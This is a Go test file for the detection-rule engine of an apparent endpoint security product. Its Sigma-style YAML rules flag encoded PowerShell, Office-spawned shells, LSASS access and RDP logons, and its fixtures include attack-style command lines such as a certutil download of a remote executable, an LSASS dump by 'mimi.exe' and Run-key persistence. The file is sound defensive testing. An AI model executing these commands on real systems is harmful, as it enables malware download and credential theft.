package rules

import (
	"os"
	"path/filepath"
	"testing"

	"pawprint/server/internal/contract"
)

const sampleYAML = `
- id: T-0001
  name: 인코딩 PowerShell
  level: high
  confidence: 80
  logsource: { product: windows, category: process_creation }
  detection:
    selection:
      image_path|endswith: ['\powershell.exe', '\pwsh.exe']
      command_line|contains: ['-enc', '-EncodedCommand', 'FromBase64String']
    condition: selection
  tags: [attack.execution, attack.t1059.001]

- id: T-0002
  name: Office 자식 스크립트
  level: critical
  confidence: high
  logsource: { product: windows, category: process_creation }
  detection:
    parent:
      parent_image_path|endswith: ['\winword.exe', '\excel.exe']
    child:
      image_path|endswith: ['\cmd.exe', '\powershell.exe']
    filter_legit:
      parent_image_path|startswith: 'C:\Program Files\LegitAddin\'
    condition: parent and child and not filter_legit
  tags: [attack.initial-access, attack.t1566.001]

- id: T-0003
  name: LSASS 접근
  level: critical
  confidence: 88
  logsource: { product: windows, category: process_access }
  detection:
    selection:
      target_image|endswith: '\lsass.exe'
    filter_known:
      image_path|endswith: ['\MsMpEng.exe']
    condition: selection and not filter_known
  tags: [attack.credential-access, attack.t1003.001]

- id: T-0004
  name: RDP 로그온
  level: info
  kind: baseline
  category: lateral
  logsource: { product: windows, category: auth_logon }
  detection:
    selection:
      logon_type: 10
    condition: selection
  tags: [attack.lateral-movement, attack.t1021.001]

- id: T-0005
  name: 1 of 테스트
  level: medium
  status: test
  logsource: { product: windows, category: process_creation }
  detection:
    sel_a:
      command_line|contains|all: ['foo', 'bar']
    sel_b:
      command_line|re: 'baz\d+'
    sel_c:
      integrity_level: High
    condition: 1 of sel_* and (sel_c or not sel_b)
  tags: [attack.execution]

- id: T-0006
  name: 비활성 룰
  level: low
  status: experimental
  logsource: { product: windows, category: network_connection }
  detection:
    selection:
      dst_port|gte: 1024
    condition: selection
  tags: [attack.command-and-control]
`

func mustSet(t *testing.T, y string) *Set {
	t.Helper()
	rs, err := Parse([]byte(y), "inline.yaml")
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	s, err := NewSet(rs)
	if err != nil {
		t.Fatalf("set: %v", err)
	}
	return s
}

func proc(image, cmd, parent string) *contract.Event {
	return &contract.Event{Common: contract.EventCommon{
		EventType: contract.EvProcessCreate, ImagePath: image, CommandLine: cmd, ParentImagePath: parent,
		IntegrityLevel: "Medium",
	}}
}

func TestParseAndMatch(t *testing.T) {
	s := mustSet(t, sampleYAML)
	if s.Len() != 6 {
		t.Fatalf("rules=%d", s.Len())
	}
	en := s.Enabled()
	if len(en) != 5 { // T-0006 은 experimental → 기본 비활성
		t.Fatalf("enabled=%d", len(en))
	}
	byID := map[string]*Rule{}
	for _, r := range en {
		byID[r.ID] = r
	}

	ps := proc(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -EnC SQBF`, `C:\Windows\explorer.exe`)
	if !byID["T-0001"].Match(ps) {
		t.Error("T-0001 should match encoded powershell")
	}
	if byID["T-0001"].Match(proc(`C:\cmd.exe`, `cmd -enc`, ``)) {
		t.Error("T-0001 must not match cmd.exe")
	}
	if byID["T-0001"].Match(&contract.Event{Common: contract.EventCommon{EventType: contract.EvImageLoad, ImagePath: `x\powershell.exe`, CommandLine: `-enc`}}) {
		t.Error("T-0001 event type prefilter failed")
	}

	office := proc(`C:\Windows\System32\cmd.exe`, `cmd /c whoami`, `C:\Program Files\Microsoft Office\WINWORD.EXE`)
	if !byID["T-0002"].Match(office) {
		t.Error("T-0002 should match winword→cmd")
	}
	legit := proc(`C:\Windows\System32\cmd.exe`, ``, `C:\Program Files\LegitAddin\winword.exe`)
	if byID["T-0002"].Match(legit) {
		t.Error("T-0002 filter_legit should suppress")
	}

	acc := &contract.Event{Common: contract.EventCommon{EventType: contract.EvProcessAccess, ImagePath: `C:\tools\dump.exe`},
		Fields: map[string]any{"target_image": `\Device\HarddiskVolume3\Windows\System32\LSASS.EXE`, "access": "0x1410"}}
	if !byID["T-0003"].Match(acc) {
		t.Error("T-0003 should match lsass access")
	}
	acc.Common.ImagePath = `C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe`
	if byID["T-0003"].Match(acc) {
		t.Error("T-0003 filter_known should suppress")
	}

	logon := &contract.Event{Common: contract.EventCommon{EventType: contract.EvAuthLogon}, Fields: map[string]any{"logon_type": float64(10)}}
	if !byID["T-0004"].Match(logon) {
		t.Error("T-0004 numeric equals via float64 failed")
	}
	if byID["T-0004"].Kind != "baseline" || byID["T-0004"].Category != "lateral" || byID["T-0004"].SeverityCode() != "info" {
		t.Errorf("T-0004 meta: kind=%s cat=%s sev=%s", byID["T-0004"].Kind, byID["T-0004"].Category, byID["T-0004"].SeverityCode())
	}

	// 1 of sel_* and (sel_c or not sel_b)
	e := proc(`a.exe`, `foo bar`, ``) // sel_a 참, sel_b 거짓, sel_c 거짓 → 참
	if !byID["T-0005"].Match(e) {
		t.Error("T-0005 case1")
	}
	e = proc(`a.exe`, `baz12`, ``) // sel_a 거짓, sel_b 참, sel_c 거짓 → 1 of 참, (false or false) → 거짓
	if byID["T-0005"].Match(e) {
		t.Error("T-0005 case2")
	}
	e.Common.IntegrityLevel = "high" // sel_c 참 → 참
	if !byID["T-0005"].Match(e) {
		t.Error("T-0005 case3")
	}
	e = proc(`a.exe`, `foo only`, ``) // |all 이므로 bar 없으면 sel_a 거짓
	if byID["T-0005"].Match(e) {
		t.Error("T-0005 contains|all")
	}

	// 토글
	if _, ok := s.SetEnabled("T-0006", true); !ok {
		t.Fatal("SetEnabled")
	}
	if len(s.Enabled()) != 6 {
		t.Error("enable toggle failed")
	}
	net := &contract.Event{Common: contract.EventCommon{EventType: contract.EvNetworkConnect}, Fields: map[string]any{"dst_port": float64(8090)}}
	var t6 *Rule
	for _, r := range s.Enabled() {
		if r.ID == "T-0006" {
			t6 = r
		}
	}
	if t6 == nil || !t6.Match(net) {
		t.Error("gte on dst_port")
	}
	net.Fields["dst_port"] = float64(80)
	if t6.Match(net) {
		t.Error("gte should reject 80")
	}

	r1, _ := s.Get("T-0001")
	if len(r1.Techniques) != 1 || r1.Techniques[0] != "T1059.001" || len(r1.Tactics) != 1 || r1.Tactics[0] != "execution" {
		t.Errorf("tags split: %+v", r1)
	}
}

func TestErrors(t *testing.T) {
	bad := []string{
		"- id: X\n  name: n\n  level: high\n  detection:\n    sel: { image_path: a }\n    condition: sel and nope\n",
		"- id: X\n  name: n\n  level: weird\n  detection:\n    sel: { image_path: a }\n",
		"- id: X\n  name: n\n  level: high\n  logsource: { category: nosuch }\n  detection:\n    sel: { image_path: a }\n",
		"- id: X\n  name: n\n  level: high\n  detection:\n    a: { image_path: a }\n    b: { image_path: b }\n",
		"- id: X\n  name: n\n  level: high\n  detection:\n    sel: { 'image_path|bogus': a }\n",
		"- id: X\n  name: n\n  level: high\n  detection:\n    sel: { 'command_line|re': '(' }\n",
	}
	for i, y := range bad {
		if _, err := Parse([]byte(y), "bad.yaml"); err == nil {
			t.Errorf("case %d: expected error", i)
		}
	}
	dup := "- id: X\n  name: n\n  level: high\n  detection:\n    sel: { image_path: a }\n- id: X\n  name: m\n  level: low\n  detection:\n    sel: { image_path: b }\n"
	rs, err := Parse([]byte(dup), "dup.yaml")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := NewSet(rs); err == nil {
		t.Error("duplicate id must fail")
	}
}

// TestRepoRules 는 저장소의 rules/ 디렉터리 전체가 파싱되는지 검사한다(배포 전 게이트).
func TestRepoRules(t *testing.T) {
	dir := filepath.Join("..", "..", "..", "rules")
	if _, err := os.Stat(dir); err != nil {
		t.Skip("rules 디렉터리 없음")
	}
	s, err := LoadDir(dir)
	if err != nil {
		t.Fatalf("LoadDir: %v", err)
	}
	if s.Len() < 11 {
		t.Errorf("rules too few: %d", s.Len())
	}
	t.Logf("loaded %d rules, %d enabled", s.Len(), len(s.Enabled()))

	// 예전 하드코딩 룰 5개가 YAML(문서 번호 체계)로도 같은 입력에 발화하는지.
	// 번호는 docs/DEFAULT_RULES.md 기준: 0010 인코딩 PS, 0001 Office→스크립트, 0061 LSASS 접근,
	// 0043 certutil 다운로드, 0020 Run 키.
	byID := map[string]*Rule{}
	for _, r := range s.Enabled() {
		byID[r.ID] = r
	}
	cases := []struct {
		id string
		ev *contract.Event
	}{
		{"PAW-R-0010", proc(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -EncodedCommand AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`, `C:\Windows\explorer.exe`)},
		{"PAW-R-0001", proc(`C:\Windows\System32\cmd.exe`, `cmd /c calc`, `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`)},
		{"PAW-R-0061", &contract.Event{Common: contract.EventCommon{EventType: contract.EvProcessAccess, ImagePath: `C:\Temp\mimi.exe`},
			Fields: map[string]any{"target_image": `C:\Windows\System32\lsass.exe`, "access": "0x1410"}}},
		{"PAW-R-0043", proc(`C:\Windows\System32\certutil.exe`, `certutil -urlcache -split -f http://x/a.exe a.exe`, `C:\Windows\System32\cmd.exe`)},
		{"PAW-R-0020", &contract.Event{Common: contract.EventCommon{EventType: contract.EvRegistryEvent, ImagePath: `C:\Temp\a.exe`},
			Fields: map[string]any{"registry_key": `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run`, "registry_value": "Updater", "registry_operation": "set_value"}}},
	}
	for _, c := range cases {
		r, ok := byID[c.id]
		if !ok {
			t.Errorf("%s: not loaded/enabled", c.id)
			continue
		}
		if !r.Match(c.ev) {
			t.Errorf("%s: expected match", c.id)
		}
	}
}
